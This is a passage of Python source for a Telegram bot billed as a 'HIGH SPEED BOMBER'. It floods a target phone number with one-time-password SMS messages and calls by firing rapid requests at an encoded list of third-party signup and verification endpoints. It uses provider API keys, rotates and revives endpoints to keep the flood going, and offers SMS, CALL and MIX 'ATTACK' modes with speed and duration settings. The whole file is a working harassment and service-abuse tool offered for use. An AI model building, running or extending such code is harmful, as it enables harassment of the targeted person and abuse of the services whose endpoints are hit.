    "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"
    "mq54TBJTk8clOevieue72v/Hl78AZe1jbw=="
)


MAX_ENDPOINTS = 1200


def _builtin_services():
    """Backup list (zlib+b64) — only used when services.json is missing/broken."""
    try:
        import base64
        import zlib

        raw = zlib.decompress(base64.b64decode(BUILTIN_GZ)).decode("utf-8")
        d = json.loads(raw)
        return list(d.get("sms") or []), list(d.get("call") or [])
    except Exception as ex:
        print("builtin load error:", ex)
        return [], []


def load_services():
    sms_raw, call_raw = [], []
    src = "none"

    p = BASE / "services.json"
    if p.exists():
        try:
            raw = json.loads(p.read_text(encoding="utf-8", errors="ignore"))
            s, c = _extract_list(raw)
            sms_raw += s
            call_raw += c
            src = "services.json"
        except Exception as ex:
            print("services.json load error:", ex)

    if not sms_raw and not call_raw:
        # NO endpoints.json / junk fallback — that file is a scraped 20k-link list
        s, c = _builtin_services()
        sms_raw += s
        call_raw += c
        src = "builtin"

    sms, call = [], []
    seen = set()
    for e in sms_raw:
        if len(sms) >= MAX_ENDPOINTS:
            break
        ep = _norm_ep(e, "sms")
        if ep and "127.0.0.1" not in ep["url"] and "localhost" not in ep["url"] and ep["url"] not in seen:
            seen.add(ep["url"])
            sms.append(ep)
    seen = set()
    for e in call_raw:
        if len(call) >= MAX_ENDPOINTS:
            break
        ep = _norm_ep(e, "call")
        if ep and "127.0.0.1" not in ep["url"] and "localhost" not in ep["url"] and ep["url"] not in seen:
            seen.add(ep["url"])
            call.append(ep)

    print(f"services source: {src} (sms={len(sms)} call={len(call)})")
    return sms, call


# ----------------------------------------------------------------------------
# providers.py loader (optional)
# ----------------------------------------------------------------------------
def load_providers():
    path = BASE / "providers.py"
    if not path.exists():
        return []
    try:
        import importlib.util
        spec = importlib.util.spec_from_file_location("providers_local", str(path))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
    except Exception as ex:
        print("providers.py load error:", ex)
        return []

    data = None
    for attr in ("PROVIDERS", "providers", "PROVIDER_LIST", "DATA", "LIST", "ALL"):
        v = getattr(mod, attr, None)
        if isinstance(v, (list, dict)):
            data = v
            break
    if data is None:
        try:
            v = mod.get_providers()
            if isinstance(v, (list, dict)):
                data = v
        except Exception:
            pass

    if isinstance(data, dict):
        data = [dict(v, name=k) for k, v in data.items() if isinstance(v, dict)]
    return data if isinstance(data, list) else []


def _sub_any(val, mapping):
    if isinstance(val, str):
        for k, v in mapping.items():
            if "{" + k + "}" in val:
                val = val.replace("{" + k + "}", str(v))
        return val
    if isinstance(val, dict):
        return {k: _sub_any(v, mapping) for k, v in val.items()}
    if isinstance(val, list):
        return [_sub_any(v, mapping) for v in val]
    return val


def provider_endpoints(providers):
    eps = []
    for p in providers:
        if not isinstance(p, dict):
            continue
        if p.get("enabled") is False:
            continue

        keys = p.get("keys") or p.get("key") or p.get("api_keys") or p.get("api_key") or []
        if isinstance(keys, str):
            keys = [keys]
        if not keys:
            continue

        url = p.get("url") or p.get("endpoint") or ""
        if not url:
            continue

        payload = _as_dict(p.get("payload") or p.get("data") or p.get("json") or {})
        if not payload:
            continue

        method = str(p.get("method") or "POST").upper()
        headers = p.get("headers") or {}
        if not isinstance(headers, dict):
            headers = {}

        sender = p.get("sender") or p.get("sender_id") or p.get("from") or ""
        template = p.get("template") or p.get("template_id") or p.get("dlt_template") or ""
        message = p.get("message") or "Your OTP code is {code}. Do not share it with anyone."

        for k in keys:
            k = str(k)
            mp = {
                "key": k, "api_key": k, "apikey": k, "auth": k, "token": k,
                "sender": sender, "sender_id": sender, "template": template,
                "template_id": template, "message": message, "code": "123456",
            }
            eps.append({
                "url": str(url),
                "method": method,
                "params": {},
                "data": _sub_any(payload, mp),
                "enc": "form",
                "headers": {str(hk): str(_sub_any(hv, mp)) for hk, hv in headers.items()},
                "cookies": {},
                "success": str(p.get("success") or p.get("identifier") or "").lower().strip(),
                "kind": "sms",
                "name": str(p.get("name") or "provider")[:40],
            })
    return eps


# ----------------------------------------------------------------------------
# Engine
# ----------------------------------------------------------------------------
class Engine:
    def __init__(self, sms_eps, call_eps, providers):
        self.sms_eps = list(sms_eps)
        self.call_eps = list(call_eps)
        self.prov_eps = provider_endpoints(providers)
        self.providers = providers
        if self.prov_eps:
            self.sms_eps = self.sms_eps + self.prov_eps

        self.alive = self._load_alive()
        self.fmt_cache = {}

        self.pool = []
        self.ep_until = {}
        self.ep_dead = {}
        self._idx = 0

        self.session = None
        self.running = False
        self.job = None
        self.pending = set()

        self.target = ""
        self.mode = "sms"
        self.speed_name = "TURBO"
        self.rps = 90
        self.duration = 120
        self.start_ts = 0.0
        self.end_ts = 0.0
        self.cooldown = 0.5
        self.max_conc = 80
        self.ep_fail = {}
        self.stats = self._blank_stats()
        self.rate = 0.0
        self._last_sent = 0
        self._last_ts = 0.0

    @staticmethod
    def _blank_stats():
        return {"sent": 0, "hit": 0, "err": 0, "s2": 0, "s4": 0, "s5": 0}

    def _load_alive(self):
        p = BASE / "alive.json"
        if not p.exists():
            return set()
        try:
            raw = json.loads(p.read_text(encoding="utf-8", errors="ignore"))
            if isinstance(raw, dict):
                raw = raw.get("alive", [])
            if isinstance(raw, list):
                out = set()
                for x in raw:
                    s = str(x)
                    if "127.0.0.1" in s or "localhost" in s:
                        continue
                    out.add(s)
                return out
        except Exception:
            pass
        return set()

    async def ensure_session(self):
        if self.session is None or self.session.closed:
            lim = max(40, min(220, int(self.max_conc) + 20))
            kw = dict(limit=lim, limit_per_host=8, ttl_dns_cache=300, ssl=False)
            try:
                conn = TCPConnector(**kw)
            except Exception:
                conn = TCPConnector(limit=lim)
            self.session = aiohttp.ClientSession(
                connector=conn,
                timeout=ClientTimeout(total=6, connect=3, sock_read=4),
                json_serialize=_json_dumps,
            )

    def _save_alive(self):
        try:
            (BASE / "alive.json").write_text(
                json.dumps({"alive": sorted(self.alive), "ts": int(time.time())}),
                encoding="utf-8",
            )
        except Exception:
            pass

    def _build_pool(self, mode):
        if mode == "sms":
            pool = list(self.sms_eps)
        elif mode == "call":
            pool = list(self.call_eps)
        else:
            pool = []
            a, b = self.sms_eps, self.call_eps
            for i in range(max(len(a), len(b))):
                if i < len(a):
                    pool.append(a[i])
                if i < len(b):
                    pool.append(b[i])

        if self.alive:
            pool.sort(key=lambda e: 0 if e["url"] in self.alive else 1)
        return pool

    def _prepare(self, pool, num):
        out = []
        mp = _phone_map(num)
        for i, ep in enumerate(pool):
            e2 = dict(ep)
            e2["id"] = i
            e2["url_final"] = _sub_num(ep["url"], mp)
            e2["fmt"] = self.fmt_cache.get(ep["url"], ep.get("enc", "form"))

            p2 = _sub_num(ep.get("params") or {}, mp)
            if p2:
                e2["params_final"] = p2

            d2 = _sub_num(ep.get("data") or {}, mp)
            if d2:
                e2["data_final"] = d2

            h = {}
            for k, v in (ep.get("headers") or {}).items():
                lk = str(k).lower()
                if lk in ("content-length", "host", "connection"):
                    continue
                h[str(k)] = str(_sub_num(v, mp))
            if not any(k.lower() == "user-agent" for k in h):
                h["User-Agent"] = mp["ua"]
            if not any(k.lower() == "accept" for k in h):
                h["Accept"] = "*/*"
            e2["headers_final"] = h

            ck = ep.get("cookies") or {}
            if isinstance(ck, dict) and ck:
                e2["cookies_final"] = {str(k): str(_sub_num(v, mp)) for k, v in ck.items()}
            out.append(e2)
        return out

    @staticmethod
    def _is_hit(ep, status, body):
        tok = (ep.get("success") or "").strip().lower()
        if tok in ("2xx", "3xx"):
            return 200 <= status < 400
        if tok in ("200",):
            return status == 200
        if tok and tok not in ("false", "null", "none", "0"):
            b = body.strip()
            if len(tok) <= 3:
                if b == tok or (f'"{tok}"' in body) or (f":{tok}" in body) or (f">{tok}<" in body):
                    return True
            elif tok in body:
                return True
            # token didn't match -> fall through to body heuristics (many lists carry junk ids)
        if status >= 400:
            return False
        if any(w in body for w in FAIL_WORDS):
            return False
        return any(w in body for w in OK_WORDS)

    async def start(self, target, mode, rps, duration, speed_name):
        if self.running:
            return False, "already running — STOP first"

        pool = self._build_pool(mode)
        if not pool:
            return False, f"no {mode.upper()} endpoints (check services.json)"

        await self.ensure_session()

        self.pool = self._prepare(pool, target)
        self.ep_until = {}
        self.ep_dead = {}
        self._idx = 0
        self.target = target
        self.mode = mode
        self.rps = max(1, int(rps))
        self.speed_name = speed_name
        self.duration = int(duration)
        self.start_ts = time.time()
        self.end_ts = self.start_ts + self.duration
        self.cooldown = max(0.05, len(self.pool) / max(1.0, self.rps) * 0.9)
        self.stats = self._blank_stats()
        self._last_sent = 0
        self._last_ts = time.monotonic()
        self.rate = 0.0
        self.max_conc = max(20, min(200, int(self.rps * 0.6) + 10))
        self.ep_fail = {}
        self.pending = set()
        self.running = True
        self.job = asyncio.create_task(self._dispatcher())
        return True, ""

    def set_speed(self, name, rps):
        self.speed_name = name
        self.rps = max(1, int(rps))
        if self.pool:
            self.cooldown = max(0.05, len(self.pool) / max(1.0, self.rps) * 0.9)
        self.max_conc = max(20, min(200, int(self.rps * 0.6) + 10))

    async def stop(self):
        if not self.running:
            return False
        self.running = False
        if self.job:
            self.job.cancel()
            self.job = None
        for t in list(self.pending):
            t.cancel()
        self.pending.clear()
        return True

    def _pick(self, pool, n):
        now = time.monotonic()
        until = self.ep_until
        idx = self._idx
        best = None
        best_t = 0.0
        for step in range(n):
            idx = (idx + 1) % n
            ep = pool[idx]
            t = until.get(ep["id"], 0.0)
            if t <= now:
                self._idx = idx
                return ep
            if best is None or t < best_t:
                best = ep
                best_t = t
        # saare endpoints benched -> sabse jaldi free hone wala hi utha lo
        # (warna attack poora chup ho jata hai, jaise CALL me hota tha)
        if best is not None:
            self._idx = best["id"]
        return best

    def _revive(self):
        """Bench huye endpoints ko wapas pool me laao — warna 1-2 min me pool khatam."""
        now = time.monotonic()
        for eid, t in list(self.ep_until.items()):
            if t <= now:
                self.ep_until.pop(eid, None)
                self.ep_dead.pop(eid, None)
        live = sum(1 for ep in self.pool if self.ep_until.get(ep["id"], 0.0) <= now)
        if live < max(3, len(self.pool) // 4):
            self.ep_until.clear()
            self.ep_dead.clear()
            self.ep_fail.clear()
        else:
            for eid in list(self.ep_fail):
                c = self.ep_fail.get(eid, 0)
                if c > 0:
                    self.ep_fail[eid] = c - 1

    async def _dispatcher(self):
        try:
            await self._run_loop()
        except asyncio.CancelledError:
            pass
        except Exception:
            traceback.print_exc()
        finally:
            self.running = False
            try:
                if self.pending:
                    await asyncio.wait_for(
                        asyncio.gather(*list(self.pending), return_exceptions=True), timeout=8
                    )
            except Exception:
                pass
            self.pending.clear()

    async def _run_loop(self):
        pool = self.pool
        n = len(pool)
        interval = 1.0 / max(1, self.rps)
        next_t = time.monotonic()
        last_revive = next_t

        while self.running:
            if time.time() >= self.end_ts:
                break

            mono = time.monotonic()
            if mono - last_revive >= 20:
                last_revive = mono
                self._revive()
            if next_t > mono:
                await asyncio.sleep(min(next_t - mono, 0.2))
                continue

            if len(self.pending) >= self.max_conc:
                await asyncio.sleep(0.005)
                next_t = time.monotonic()
                continue

            ep = self._pick(pool, n)
            if ep is None:
                await asyncio.sleep(0.01)
                next_t = time.monotonic()
                continue

            t = asyncio.create_task(self._fire(ep))
            self.pending.add(t)
            t.add_done_callback(self.pending.discard)
            next_t += interval
            if next_t < mono:
                next_t = mono

        self.running = False
        try:
            if self.pending:
                await asyncio.wait_for(
                    asyncio.gather(*list(self.pending), return_exceptions=True), timeout=8
                )
        except Exception:
            pass
        self.pending.clear()

    def _penalize(self, ep, secs):
        eid = ep["id"]
        c = self.ep_fail.get(eid, 0) + 1
        self.ep_fail[eid] = c
        if c >= 4:
            secs = max(secs, 90)
        if c > 4:
            self.ep_fail[eid] = 4
        now = time.monotonic()
        self.ep_until[eid] = now + secs
        self.ep_dead[eid] = now + secs

    async def _send_once(self, ep, fmt):
        kwargs = {"headers": ep["headers_final"]}
        if ep.get("params_final"):
            kwargs["params"] = ep["params_final"]
        if ep.get("cookies_final"):
            kwargs["cookies"] = ep["cookies_final"]
        d = ep.get("data_final")
        if d:
            if fmt == "json":
                kwargs["json"] = d
            else:
                kwargs["data"] = d
        async with self.session.request(ep["method"], ep["url_final"], **kwargs) as r:
            body = (await r.content.read(2000)).decode("utf-8", "ignore").lower()
            return r.status, body

    async def _fire(self, ep):
        st = self.stats
        st["sent"] += 1
        try:
            fmt = ep.get("fmt", "form")
            status, body = await self._send_once(ep, fmt)

            if ep.get("data_final") and status in (400, 406, 415, 422):
                alt = "json" if fmt == "form" else "form"
                try:
                    st2, b2 = await self._send_once(ep, alt)
                    if st2 < 400 and self._is_hit(ep, st2, b2):
                        self.fmt_cache[ep["url"]] = alt
                        ep["fmt"] = alt
                        status, body = st2, b2
                except Exception:
                    pass

            now = time.monotonic()

            if 200 <= status < 300:
                st["s2"] += 1
            elif 400 <= status < 500:
                st["s4"] += 1
            else:
                st["s5"] += 1

            if status < 400 and self._is_hit(ep, status, body):
                st["hit"] += 1
                self.ep_fail.pop(ep["id"], None)
                if ep["url"] not in self.alive:
                    self.alive.add(ep["url"])
                self.ep_until[ep["id"]] = now + self.cooldown
                self.ep_dead.pop(ep["id"], None)
            elif status in (403, 404, 405, 410):
                self._penalize(ep, 25)
            elif status == 429:
                self.ep_until[ep["id"]] = now + 12
                self.ep_dead[ep["id"]] = now + 12
            elif status >= 500:
                self._penalize(ep, 20)
            else:
                self.ep_until[ep["id"]] = now + self.cooldown
                self.ep_dead.pop(ep["id"], None)
        except asyncio.CancelledError:
            raise
        except Exception:
            st["err"] += 1
            self._penalize(ep, 60)

    def sample_rate(self):
        now = time.monotonic()
        dt = now - self._last_ts
        if dt >= 0.5:
            sent = self.stats["sent"]
            self.rate = (sent - self._last_sent) / dt
            self._last_sent = sent
            self._last_ts = now
        return self.rate

    def alive_count(self):
        now = time.monotonic()
        dead = self.ep_dead
        return sum(1 for ep in self.pool if dead.get(ep["id"], 0.0) <= now)

    # --- diag ---------------------------------------------------------------
    async def diag(self, target, concurrency=60):
        await self.ensure_session()
        eps = self._prepare(list(self.sms_eps) + list(self.call_eps), target)
        sem = asyncio.Semaphore(concurrency)
        alive = set()
        ok_count = 0
        total = len(eps)

        async def test(ep):
            async with sem:
                try:
                    fmt = ep.get("fmt", "form")
                    status, body = await self._send_once(ep, fmt)
                    if self._is_hit(ep, status, body):
                        return ep["url"], True
                    if ep.get("data_final") and status in (400, 406, 415, 422):
                        alt = "json" if fmt == "form" else "form"
                        st2, b2 = await self._send_once(ep, alt)
                        if self._is_hit(ep, st2, b2):
                            self.fmt_cache[ep["url"]] = alt
                            return ep["url"], True
                    return ep["url"], False
                except Exception:
                    return ep["url"], False

        # chunked so we don't spawn 900 tasks at once (low-RAM hosting)
        for i in range(0, total, 120):
            chunk = eps[i:i + 120]
            results = await asyncio.gather(*[test(ep) for ep in chunk])
            for url, ok in results:
                if ok:
                    alive.add(url)
                    ok_count += 1

        self.alive |= alive
        if alive:
            self._save_alive()

        return {"total": total, "alive": ok_count}


# ----------------------------------------------------------------------------
# UI texts
# ----------------------------------------------------------------------------
def menu_text():
    e = engine
    status = "🟢 idle" if not e.running else "🔴 running"
    return (
        f"👑 {TAG}\n"
        "⚡ <b>HIGH SPEED BOMBER</b>\n\n"
        f"📡 sms <b>{fmt_num(len(e.sms_eps))}</b> · 📞 call <b>{fmt_num(len(e.call_eps))}</b>\n"
        f"🎚 {e.speed_name} · {e.rps}/s\n"
        f"{status}\n\n"
        "pick one 👇"
    )


def live_text():
    e = engine
    now = time.time()
    elapsed = now - e.start_ts
    remain = max(0, e.end_ts - now)
    st = e.stats
    pool = len(e.pool)
    alive = e.alive_count()
    mode_label = {"sms": "SMS", "call": "CALL", "mix": "MIX"}.get(e.mode, "SMS")
    icon = "🟢" if e.running else "🔴"
    bar_len = 12
    done = 0 if e.duration <= 0 else min(bar_len, int(bar_len * elapsed / e.duration))
    bar = "▰" * done + "▱" * (bar_len - done)

    return (
        f"{icon} <b>{mode_label} BOMBER</b>\n"
        f"📱 <b>{e.target}</b>\n"
        f"🎚 {e.speed_name} · {e.rps}/s\n"
        f"⏱ {fmt_time(elapsed)} / {fmt_time(e.duration)} · {fmt_time(remain)} left\n"
        f"{bar}\n\n"
        f"sent <b>{fmt_num(st['sent'])}</b> · hit <b>{fmt_num(st['hit'])}</b>\n"
        f"alive <b>{alive}/{pool}</b> · rate <b>{e.rate:.0f}/s</b>\n"
        f"2xx {fmt_num(st['s2'])} · 4xx {fmt_num(st['s4'])} · err {fmt_num(st['err'])}\n"
        f"workers <b>{fmt_num(e.max_conc)}</b>"
    )


def summary_text():
    e = engine
    st = e.stats
    elapsed = max(1.0, time.time() - e.start_ts)
    avg = st["sent"] / elapsed
    mode_label = {"sms": "SMS", "call": "CALL", "mix": "MIX"}.get(e.mode, "SMS")
    return (
        f"✅ <b>stopped · {mode_label}</b>\n"
        f"📱 <b>{e.target}</b>\n"
        f"⏱ {fmt_time(elapsed)} · {e.speed_name} {e.rps}/s\n\n"
        f"sent <b>{fmt_num(st['sent'])}</b> · hit <b>{fmt_num(st['hit'])}</b>\n"
        f"avg <b>{avg:.0f}/s</b>\n"
        f"2xx {fmt_num(st['s2'])} · 4xx {fmt_num(st['s4'])} · err {fmt_num(st['err'])}"
    )


def guide_text():
    return (
        "⚡ <b>how to</b>\n\n"
        "1 · SMS / CALL / MIX dabao\n"
        "2 · number bhejo (country code)\n"
        "3 · time chuno\n"
        "4 · live panel khud chalta hai\n"
        "5 · 🛑 STOP — kabhi bhi\n\n"
        "/speed  /stats  /stop  /diag  /providers"
    )


def providers_text():
    e = engine
    lines = ["🔌 <b>providers</b>", ""]
    if not e.providers:
        lines.append("providers.py missing ya khali.")
    else:
        for p in e.providers[:30]:
            if not isinstance(p, dict):
                continue
            name = p.get("name") or p.get("id") or "?"
            enabled = p.get("enabled", True)
            keys = p.get("keys") or p.get("key") or []
            if isinstance(keys, str):
                keys = [keys]
            lines.append(f"{'🟢' if enabled else '🔴'} <b>{name}</b> · {len(keys)} keys")
    lines.append("")
    lines.append(f"endpoints <b>{fmt_num(len(e.prov_eps))}</b>")
    return "\n".join(lines)


# ----------------------------------------------------------------------------
# Keyboards  (one screen = one keyboard, with back)
# ----------------------------------------------------------------------------
def b(text, data):
    return InlineKeyboardButton(text=sc(text), callback_data=data)


def back_row():
    return [b("← back", "menu")]


def main_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [b("⚡ SMS", "s:sms"), b("📞 CALL", "s:call"), b("🔥 MIX", "s:mix")],
        [b("🎚 speed", "s:speed"), b("📊 stats", "s:stats")],
        [b("🧪 test api", "s:test"), b("📖 guide", "s:guide")],
        [b("🛑 stop", "s:stop")],
    ])


def mode_kb():
    return InlineKeyboardMarkup(inline_keyboard=[back_row()])


def speed_kb():
    rows = []
    row = []
    for name, rps in SPEEDS:
        row.append(b(f"{name} · {rps}/s", f"spd:{name}:{rps}"))
        if len(row) == 2:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append(back_row())
    return InlineKeyboardMarkup(inline_keyboard=rows)


def dur_kb(mode):
    rows = []
    row = []
    for sec, label in DURATIONS:
        row.append(b(label, f"go:{mode}:{sec}"))
        if len(row) == 4:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append(back_row())
    return InlineKeyboardMarkup(inline_keyboard=rows)


def live_kb():
    return InlineKeyboardMarkup(inline_keyboard=[[
        b("🛑 stop", "stop"),
        b("↻ refresh", "refresh"),
    ]])


def stats_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [b("↻ refresh", "s:stats")],
        back_row(),
    ])


# ----------------------------------------------------------------------------
# Bot
# ----------------------------------------------------------------------------
def make_bot(token):
    try:
        from aiogram.client.default import DefaultBotProperties
        return Bot(token, default=DefaultBotProperties(parse_mode="HTML"))
    except Exception:
        return Bot(token, parse_mode="HTML")


dp = Dispatcher()
user_state = {}
engine = None


async def safe_edit(cb, text, kb=None):
    if not isinstance(cb.message, Message):
        return
    try:
        await cb.message.edit_text(sc(text), reply_markup=kb)
    except TelegramBadRequest:
        pass
    except Exception:
        pass


async def screen_send(m, text, kb):
    """Naya screen bhejo (purana jahan hai wahan)."""
    return await m.answer(sc(text), reply_markup=kb)


async def screen_edit(m, text, kb):
    try:
        await m.edit_text(sc(text), reply_markup=kb)
        return True
    except Exception:
        await m.answer(sc(text), reply_markup=kb)
        return False


@dp.errors()
async def on_error(event: ErrorEvent):
    try:
        print("handler error:", repr(event.exception)[:200])
    except Exception:
        pass
    return True


async def live_updater(bot, chat_id, message_id):
    last_text = ""
    while True:
        await asyncio.sleep(1.5)
        engine.sample_rate()
        txt = live_text()
        if txt != last_text:
            try:
                await bot.edit_message_text(
                    text=sc(txt), chat_id=chat_id, message_id=message_id,
                    reply_markup=live_kb() if engine.running else None,
                )
                last_text = txt
            except TelegramBadRequest:
                pass
            except Exception:
                break
        if not engine.running:
            break

    try:
        await bot.edit_message_text(
            text=sc(summary_text()), chat_id=chat_id, message_id=message_id,
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[back_row()]),
        )
    except Exception:
        try:
            await bot.send_message(
                chat_id, sc(summary_text()),
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[back_row()]),
            )
        except Exception:
            pass


# --- screens ----------------------------------------------------------------
def scr_mode(mode):
    label = {"sms": "SMS", "call": "CALL", "mix": "MIX"}[mode]
    txt = (
        f"⚡ <b>{label} ATTACK</b>\n\n"
        "📱 number bhejo (country code ke saath)\n"
        "<code>919876543210</code>\n\n"
        f"🎚 {engine.speed_name} · {engine.rps}/s"
    )
    return txt, mode_kb()


def scr_speed():
    txt = f"🎚 <b>speed</b>\nnow <b>{engine.speed_name} · {engine.rps}/s</b>\n\npick 👇"
    return txt, speed_kb()


def scr_stats():
    if engine.running:
        engine.sample_rate()
        return live_text(), live_kb()
    txt = (
        "📊 <b>stats</b>\n\nidle\n"
        f"🎚 {engine.speed_name} · {engine.rps}/s\n"
        f"📡 {fmt_num(len(engine.sms_eps))} · 📞 {fmt_num(len(engine.call_eps))}"
    )
    return txt, stats_kb()


def scr_guide():
    return guide_text(), InlineKeyboardMarkup(inline_keyboard=[back_row()])


# --- commands ---------------------------------------------------------------
@dp.message(CommandStart())
async def cmd_start(m: Message):
    user_state.pop(m.from_user.id, None)
    try:
        await m.answer(sc("👑 Sᴀᴡᴀɴ · @UR_SAVAN\n⚡ Hɪɢʜ sᴘᴇᴇᴅ ʙᴏᴍʙᴇʀ"), reply_markup=ReplyKeyboardRemove())
    except Exception:
        pass
    await m.answer(sc(menu_text()), reply_markup=main_kb())


@dp.message(Command("help", "guide"))
async def cmd_help(m: Message):
    txt, kb = scr_guide()
    await screen_send(m, txt, kb)


@dp.message(Command("speed"))
async def cmd_speed(m: Message):
    txt, kb = scr_speed()
    await screen_send(m, txt, kb)


@dp.message(Command("stats"))
async def cmd_stats(m: Message):
    txt, kb = scr_stats()
    await screen_send(m, txt, kb)


@dp.message(Command("stop"))
async def cmd_stop(m: Message):
    if await engine.stop():
        await screen_send(m, summary_text(), InlineKeyboardMarkup(inline_keyboard=[back_row()]))
    else:
        await screen_send(m, "no job running.", InlineKeyboardMarkup(inline_keyboard=[back_row()]))


@dp.message(Command("providers"))
async def cmd_providers(m: Message):
    await screen_send(m, providers_text(), InlineKeyboardMarkup(inline_keyboard=[back_row()]))


@dp.message(Command("diag"))
async def cmd_diag(m: Message):
    if engine.running:
        await screen_send(m, "job running — STOP first, then /diag",
                          InlineKeyboardMarkup(inline_keyboard=[back_row()]))
        return
    parts = (m.text or "").split(maxsplit=1)
    target = re.sub(r"[^\d]", "", parts[1]) if len(parts) > 1 else (engine.target or "9999999999")
    if not (7 <= len(target) <= 15):
        target = "9999999999"

    wait_msg = await screen_send(
        m,
        f"🧪 <b>test api</b>\n"
        f"{len(engine.sms_eps) + len(engine.call_eps)} endpoints · <code>{target}</code>\n\n"
        "⏳ testing... 15–40s",
        InlineKeyboardMarkup(inline_keyboard=[back_row()]),
    )
    await run_diag(wait_msg, target)


async def run_diag(wait_msg, target):
    try:
        res = await engine.diag(target)
        await wait_msg.edit_text(
            sc(f"🧪 <b>done</b>\n\nlive <b>{res['alive']}</b> / {res['total']}\n\nsaved → alive.json"),
            reply_markup=InlineKeyboardMarkup(inline_keyboard=[back_row()]),
        )
    except Exception as ex:
        try:
            await wait_msg.edit_text(
                sc(f"❌ diag error: <code>{str(ex)[:120]}</code>"),
                reply_markup=InlineKeyboardMarkup(inline_keyboard=[back_row()]),
            )
        except Exception:
            pass


# --- free text (number input) ----------------------------------------------
@dp.message(F.text)
async def on_text(m: Message):
    st = user_state.get(m.from_user.id)
    if st and st.get("step") == "number":
        num = re.sub(r"[^\d]", "", m.text or "")
        if not (7 <= len(num) <= 15):
            await screen_send(m, "❌ bad number\ne.g. <code>919876543210</code>", mode_kb())
            return
        st["target"] = num
        st["step"] = "duration"
        target_msg = st.get("msg")
        txt = f"📱 <b>{num}</b>\n\n⏱ time?"
        kb = dur_kb(st["mode"])
        if target_msg is not None:
            try:
                await target_msg.edit_text(sc(txt), reply_markup=kb)
                return
            except Exception:
                pass
        await screen_send(m, txt, kb)
        return

    # koi state nahi -> main menu screen only
    await m.answer(sc(menu_text()), reply_markup=main_kb())


# --- callbacks: screen router ------------------------------------------------
@dp.callback_query(F.data == "menu")
async def cb_menu(cb: CallbackQuery):
    await cb.answer()
    user_state.pop(cb.from_user.id, None)
    await safe_edit(cb, menu_text(), main_kb())


@dp.callback_query(F.data.startswith("s:"))
